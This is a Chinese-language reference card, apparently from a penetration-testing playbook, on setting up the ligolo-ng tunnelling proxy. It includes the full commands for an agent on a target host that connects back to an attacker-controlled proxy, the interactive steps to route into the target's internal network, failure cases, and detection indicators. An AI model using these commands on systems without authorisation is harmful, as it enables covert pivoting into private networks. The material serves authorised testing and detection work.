# ligolo-ng 隧道代理（R-TOOL-07）

- 服务：ligolo-ng 隧道代理（TUN 接口） ｜ 端口：proxy 监听 `<PROXY_PORT>`（agent 接入）、本地 API `<API_PORT>`（默认回环） ｜ 动作：启动 proxy 与 agent，在交互 CLI 中创建 TUN 接口并添加路由、启动隧道 ｜ 工具：`ligolo-proxy`、`ligolo-agent` ｜ 适用系统与版本：Linux（另支持 Windows/macOS 两端）；ligolo-ng 0.9.x（Kali 包 0.9.2-0kali1） ｜ 前提：创建 TUN 接口需要 root 或 `CAP_NET_ADMIN`；`ligolo-proxy` 是交互式 CLI，必须保持 stdin 打开，否则立即退出 ｜ 占位符：`<PROXY_HOST>`、`<PROXY_PORT>`、`<API_PORT>`、`<IFNAME>`、`<CIDR>` ｜ 证据状态：靶场实测

## 启动 proxy 与 agent

`(while true; do sleep 5; done) | ligolo-proxy -laddr 0.0.0.0:<PROXY_PORT> -api-laddr 127.0.0.1:<API_PORT> -selfcert -nobanner`
条件：在可控主机以 root 启动代理、等待 agent 回连时使用；前置循环管道保持 stdin 打开。
作用：`-laddr` 为 agent 接入监听地址、`-api-laddr` 为本地 Web/API 地址、`-selfcert` 生成自签证书、`-nobanner` 精简输出。agent 连上后日志出现 `Agent joined. id=... remote="..."`。
`ligolo-agent -connect <PROXY_HOST>:<PROXY_PORT> -ignore-cert -retry </dev/null &`
条件：在目标主机运行 agent 回连 proxy 时使用；`-ignore-cert` 接受 proxy 的自签证书，`-retry` 断线自动重连。
作用：成功输出 `Connection established addr="..."`；`</dev/null` 释放终端输入并配合 `&` 后台运行。

## 交互命令序列（proxy 提示符下依次输入）

`help` 列出全部交互命令；`session` 查看会话并进入选择，输入会话编号 `1` 选中该 agent；`session_list` 确认状态为 `Online`；`ifcreate --name <IFNAME>` 创建 TUN 接口；`route_add --name <IFNAME> --route <CIDR>` 把网段路由指向该接口；`tunnel_start --tun <IFNAME>` 启动隧道转发。成功时分别输出 `Interface created!`、`Route created.`、`Starting tunnel to ... (id)`。

## 预期输出与失败分支

- agent 未加入就执行命令：`error: no sessions available` 或 `error: please, select an agent using the session command`；先等 `session_list` 出现 `Online` 会话，或在脚本中 sleep 等待 agent 连接。
- proxy 进程启动后立刻退出：stdin 被关闭（如 `</dev/null` 或管道结束）；改用长驻循环管道或交互终端。
- 非 root 运行：创建 TUN 时报 `ioctl(TUNSETIFF): Operation not permitted`，需 root 或 `CAP_NET_ADMIN`。
- 建立后 `ip -br addr show <IFNAME>` 可能显示接口 `DOWN`、`ip route` 显示 `<CIDR> dev <IFNAME> linkdown`，此时新路由尚不可转发，需 `tunnel_start` 成功并等待接口就绪。
- 目标网段不可达：确认 `<CIDR>` 覆盖目标、agent 侧到目标可路由、proxy 主机未与本机路由冲突。

## 对应检测观测

- 进程命令行出现 `ligolo-proxy`/`ligolo-agent`；自签 TLS 的持久回连（常见端口 11601）与新建 TUN 接口是主机侧明显线索。
- Linux 侧 `ip link` 新增 tun 设备、`dmesg`/内核日志中的 tun 创建记录。

## 来源与许可

- ligolo-ng 0.9.x（nicocha30），AGPL-3.0；项目自行补写，MIT 许可。
- 卡片只保留命令与判读，不含单机输出记录。
